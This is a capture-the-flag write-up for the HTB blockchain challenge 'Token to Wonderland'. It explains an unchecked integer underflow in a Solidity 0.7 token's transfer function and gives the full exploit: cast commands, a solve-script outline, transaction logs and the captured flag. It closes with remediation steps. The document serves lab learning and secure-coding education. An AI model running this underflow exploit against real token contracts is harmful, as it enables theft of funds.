# HTB "Wonderland" — Token to Wonderland: Exploit Report

## 1. Executive Summary

| Item | Value |
|---|---|
| Challenge | HTB Blockchain — *Wonderland* ("Token to Wonderland") |
| Endpoint | `http://154.57.164.77:35325` |
| RPC | `http://154.57.164.77:35325/rpc` (chainId `31337` / `0x7a69`) |
| Vulnerability | Unchecked `uint256` integer underflow in `SilverCoin._transfer` (Solidity `^0.7.0`) |
| Impact | Attacker can create a near-`2^256` token balance from 100 SVC, approve the Shop, and buy the 25,000,000 SVC "Golden Key" |
| Flag | **`********************}`** |

**One-line exploit:** In `SilverCoin._transfer`, the balance check is written as
`require(fromBalance - amount >= 0, ...)`. Because the contracts compile with Solidity `0.7.0`,
arithmetic is unchecked. If `amount > fromBalance`, the subtraction wraps around to a huge positive
number, so the `require` always succeeds and the attacker's balance underflows to `2^256 - (amount - balance)`.
The attacker then approves the `Shop` for `25,000,000` SVC and calls `buyItem(2)` to become the owner of
the Golden Key, which satisfies `Setup.isSolved(player)`.

---

## 2. Challenge Architecture

### 2.1 `Setup.sol`

```solidity
contract Setup {
    Shop public immutable TARGET;

    constructor(address _player) payable {
        require(msg.value == 1 ether);
        SilverCoin silverCoin = new SilverCoin();
        silverCoin.transfer(_player, 100);
        TARGET = new Shop(address(silverCoin));
    }

    function isSolved(address _player) public view returns (bool) {
        (,, address ownerOfKey) = TARGET.viewItem(2);
        return ownerOfKey == _player;
    }
}
```

* Deploys the `SilverCoin` ERC-20 and gives the player **100 SVC** (note: the token has 18 decimals,
  so this is `100` base units — effectively dust).
* Deploys the `Shop` with the token address.
* The win condition is **ownership of item index `2`** (the "Golden Key").

### 2.2 `Shop.sol`

```solidity
items.push(Item("Diamond Necklace", 1_000_000, address(this)));   // index 0
items.push(Item("Ancient Stone",      70_000, address(this)));   // index 1
items.push(Item("Golden Key",     25_000_000, address(this)));   // index 2

function buyItem(uint256 _index) public {
    Item memory _item = items[_index];
    require(_item.owner == address(this), "Item already sold");
    bool success = silverCoin.transferFrom(msg.sender, address(this), _item.price);
    require(success, "Payment failed!");
    items[_index].owner = msg.sender;
}
```

* The Golden Key costs **25,000,000 SVC** — far more than the player's 100 SVC.
* Payment is pulled via `SilverCoin.transferFrom(msg.sender, address(this), price)`.
* The `Shop` contract is its own inventory owner until an item is bought.

### 2.3 `SilverCoin.sol` (vulnerable ERC-20)

`pragma solidity ^0.7.0;` — compiler arithmetic is **unchecked** (no automatic overflow/underflow reverts,
which only arrived in Solidity 0.8.0).

Vulnerable function (`_transfer`, lines 64–73):

```solidity
function _transfer(address from, address to, uint256 amount) internal {
    require(from != address(0), "ERC20: transfer from the zero address");
    require(to != address(0), "ERC20: transfer to the zero address");

    uint256 fromBalance = _balances[from];
    require(fromBalance - amount >= 0, "ERC20: transfer amount exceeds balance"); // <-- BUG
    _balances[from] = fromBalance - amount;
    _balances[to] += amount;
    emit Transfer(from, to, amount);
}
```

Why this is broken:

1. `fromBalance` and `amount` are both `uint256`.
2. In Solidity 0.7, `fromBalance - amount` is computed modulo `2^256`.
3. If `amount > fromBalance`, the result is `2^256 + fromBalance - amount`, which is always `>= 0`.
4. `require(... >= 0)` is therefore always true for any `uint256` expression.
5. The assignment `_balances[from] = fromBalance - amount` stores the wrapped gigantic value, while
   `_balances[to] += amount` credits `to` with the full `amount`.
6. `transfer(address,uint256)` is public and calls `_transfer(msg.sender, to, amount)`.

For comparison, `_transferFrom` (used by `transferFrom` / `Shop.buyItem`) is written correctly:

```solidity
require(fromBalance >= amount, "ERC20: transfer amount exceeds balance");
```

So `buyItem` itself cannot underflow the balance — but once the attacker inflates their balance through
the vulnerable `transfer`, `transferFrom` works normally against that inflated balance.

---

## 3. Vulnerability Classification

* **CWE-191**: Integer Underflow (Wrap or Wraparound)
* **SWC-101**: Integer Overflow and Underflow
* **Root cause**: unchecked arithmetic in Solidity `<0.8.0` combined with an invalid balance check
  (`x - y >= 0` is a tautology for unsigned integers), plus missing use of `SafeMath` / OZ ERC20.
* **Business logic flaw**: the faucet gives 100 SVC while the target item costs 25,000,000 SVC,
  forcing the attacker to find a way to fabricate balance — and the token permits it.

---

## 4. Exploit Walkthrough

Initial state:
* `player` = address from `/connection_info`, holds `100` SVC and 5000 ETH.
* `Shop.items[2]` = Golden Key, price `25,000,000`, owner = `Shop`.
* `Setup.isSolved(player)` = `false`.

### Step 1 — Find the `SilverCoin` address

The `Shop` stores `silverCoin` in storage slot `1` (slot 0 is the `items` array):

```bash
cast storage --rpc-url $RPC $TARGET 1
```

### Step 2 — Trigger the underflow with `transfer`

Call `SilverCoin.transfer(Shop, 1000)` from the player, whose balance is only `100`.

```text
_balances[player] = 100 - 1000  (mod 2^256)
                  = 115792089237316195423570985008687907853269984665640564039457584007913129639036
```

The `require(fromBalance - amount >= 0)` check passes because the wrapped value is positive.

### Step 3 — Approve the Shop

Approve the Shop to spend `25,000,000` SVC:

```bash
cast send ... $COIN "approve(address,uint256)" $TARGET 25000000
```

### Step 4 — Buy the Golden Key

```bash
cast send ... $TARGET "buyItem(uint256)" 2
```

Inside `buyItem`:
* `silverCoin.transferFrom(player, Shop, 25000000)` → `_spendAllowance` sees allowance `25,000,000` → OK.
* `_transferFrom` checks `fromBalance (≈ 2^256) >= 25,000,000` → OK.
* `items[2].owner` is set to `player`.

### Step 5 — Verify and claim the flag

```bash
cast call ... $SETUP "isSolved(address)(bool)" $PLAYER   # true
curl -s http://154.57.164.77:35325/flag                  # HTB{und32f10w_70_937_7h3_k3y}
```

`/flag` restarts the chain, rotating all addresses, as specified.

---

## 5. Execution Evidence

### Run #1 (manual, via `cast`)

Connection info:

* Player: `0x15460B4cCB92d91eFA9ad7E3A980F5d50ca3e503`
* Setup: `0xEA76F575856A92A342aD115e575364231798ed6F`
* Shop (Target): `0x2A82790616a8C4B3D414036C67D85B7Ce5167a60`
* SilverCoin: `0xafb6b8a605c9cb569083a6d7f445fef24e0fe707`

| Step | Call | Tx Hash | Status |
|---|---|---|---|
| 1 | `transfer(Shop, 1000)` (underflow) | `0x8be6ba7c4a7880adb0cd9666c6aaa44dce0a5961f97ff8b292a33b6838f04efe` | `0x1` |
| 2 | `approve(Shop, 25000000)` | `0x663247f8526e57e2bfa3575c3ca375ae98115b6b41bf295fbd48c309f503e920` | `0x1` |
| 3 | `Shop.buyItem(2)` | `0xe22efa1da451271cfc623e0ced7407121a7fc5c6b490a095f15d4ae0f14feaf2` | `0x1` |

Results:
* `balanceOf(player)` after step 1:
  `115792089237316195423570985008687907853269984665640564039457584007913129639036`
* `Shop.viewItem(2)` after step 3:
  `"Golden Key", 25000000, 0x15460B4cCB92d91eFA9ad7E3A980F5d50ca3e503`
* `Setup.isSolved(player)` → `true`
* `GET /flag` → `HTB{und32f10w_70_937_7h3_k3y}` (HTTP 200)

Full transcript: `artifacts/manual_run_transcript.txt`.

### Run #2 (automated, `exploit/solve.sh`, fresh post-restart instance)

* Player: `0x827b0E32530E1ef1bF232F8B694410ad496c00Eb`
* Setup: `0xCF7a9e91E01889e84a6301767AA211d2c6468F41`
* Shop: `0xCC3874AF195E2536423aAd7C46C69CA6cd87827E`
* SilverCoin: `0x961c4e22699ac6457aad84106ec0b5c46f99e893`

| Step | Tx Hash | Block | Gas |
|---|---|---|---|
| `transfer(Shop, 1000)` | `0x04ac6a33f1a62e4a2c92cab28c141f3ee87bcf0b05b1ed8137db87a081bf31ea` | 2 | 51,323 |
| `approve(Shop, 25000000)` | `0x284e6f66bd36243ec50ba54a924cd226ff0d4f4e4ec0ea59b1b1620baea88a20` | 3 | 46,160 |
| `buyItem(2)` | `0x5b6ee90b76e6d4352e47a595fafc7d1de96ac8543e8474fabb88d8bb99a7a12f` | 4 | 54,113 |

* `isSolved(player)` → `true`, flag returned: `**************************`.
* Log: `exploit/execution_log.txt`; flag: `exploit/flag.txt`.

---

## 6. Reproduction Steps

### 6.1 Automated (recommended)

```bash
cd exploit
./solve.sh
# Optional: BASE=http://154.57.164.77:35325 ./solve.sh
```

`exploit/solve.sh` reads `/connection_info`, derives the SilverCoin address from Shop storage slot 1,
executes the three transactions, verifies `isSolved`, and prints the flag.

### 6.2 Manual (with Foundry `cast`)

```bash
BASE=http://154.57.164.77:35325
RPC=$BASE/rpc

INFO=$(curl -s $BASE/connection_info)
PK=$(echo "$INFO" | python3 -c 'import sys,json;print(json.load(sys.stdin)["PrivateKey"])')
PLAYER=$(echo "$INFO" | python3 -c 'import sys,json;print(json.load(sys.stdin)["Address"])')
SETUP=$(echo "$INFO" | python3 -c 'import sys,json;print(json.load(sys.stdin)["setupAddress"])')
TARGET=$(echo "$INFO" | python3 -c 'import sys,json;print(json.load(sys.stdin)["TargetAddress"])')

# SilverCoin is Shop storage slot 1
COIN=0x$(cast storage --rpc-url $RPC $TARGET 1 | sed 's/^0x000000000000000000000000//')

# Verify initial state
cast call --rpc-url $RPC $TARGET "viewItem(uint256)(string,uint256,address)" 2
cast call --rpc-url $RPC $SETUP "isSolved(address)(bool)" $PLAYER   # false

# 1) Underflow transfer: 1000 SVC from a 100 SVC balance
cast send --rpc-url $RPC --private-key $PK $COIN "transfer(address,uint256)" $TARGET 1000
cast call --rpc-url $RPC $COIN "balanceOf(address)(uint256)" $PLAYER

# 2) Approve Shop for the Golden Key price (25,000,000)
cast send --rpc-url $RPC --private-key $PK $COIN "approve(address,uint256)" $TARGET 25000000

# 3) Buy Golden Key (index 2)
cast send --rpc-url $RPC --private-key $PK $TARGET "buyItem(uint256)" 2

# 4) Confirm and claim flag
cast call --rpc-url $RPC $TARGET "viewItem(uint256)(string,uint256,address)" 2
cast call --rpc-url $RPC $SETUP "isSolved(address)(bool)" $PLAYER   # true
curl -s $BASE/flag
```

> Note: calling `/flag` resets the chain, so a subsequent `/connection_info` returns new addresses.

---

## 7. Remediation

1. **Use Solidity `^0.8.0` or later** so arithmetic overflow/underflow reverts automatically.
2. If stuck on 0.7.x, use **OpenZeppelin `SafeMath`** (or a battle-tested `ERC20` implementation),
   particularly for balance deductions.
3. Fix the condition itself:
   ```solidity
   // before (broken tautology)
   require(fromBalance - amount >= 0, "ERC20: transfer amount exceeds balance");
   // after
   require(fromBalance >= amount, "ERC20: transfer amount exceeds balance");
   ```
4. Add invariant/echidna tests asserting `balanceOf` never exceeds `totalSupply`.
5. Re-balance the game economics so the target item is attainable via legitimate gameplay (or the
   faucet provides adequate funds) rather than only through a bug.

---

## 8. Project File Index

```text
.
├── REPORT.md                                # this report
├── challenge_scenario.txt                   # original challenge narrative
├── a12c7357-d856-4e10-9a28-e90ea69a5e6c.zip # original challenge archive
├── blockchain_token_to_wonderland/          # vulnerable source code (unmodified)
│   ├── Setup.sol
│   ├── Shop.sol
│   └── SilverCoin.sol
├── artifacts/
│   └── manual_run_transcript.txt            # run #1: tx hashes, states, flag
└── exploit/
    ├── solve.sh                             # automated end-to-end exploit
    ├── inspect.sh                           # read-only state recon script
    ├── execution_log.txt                    # run #2 captured log
    └── flag.txt                             # captured flag
```
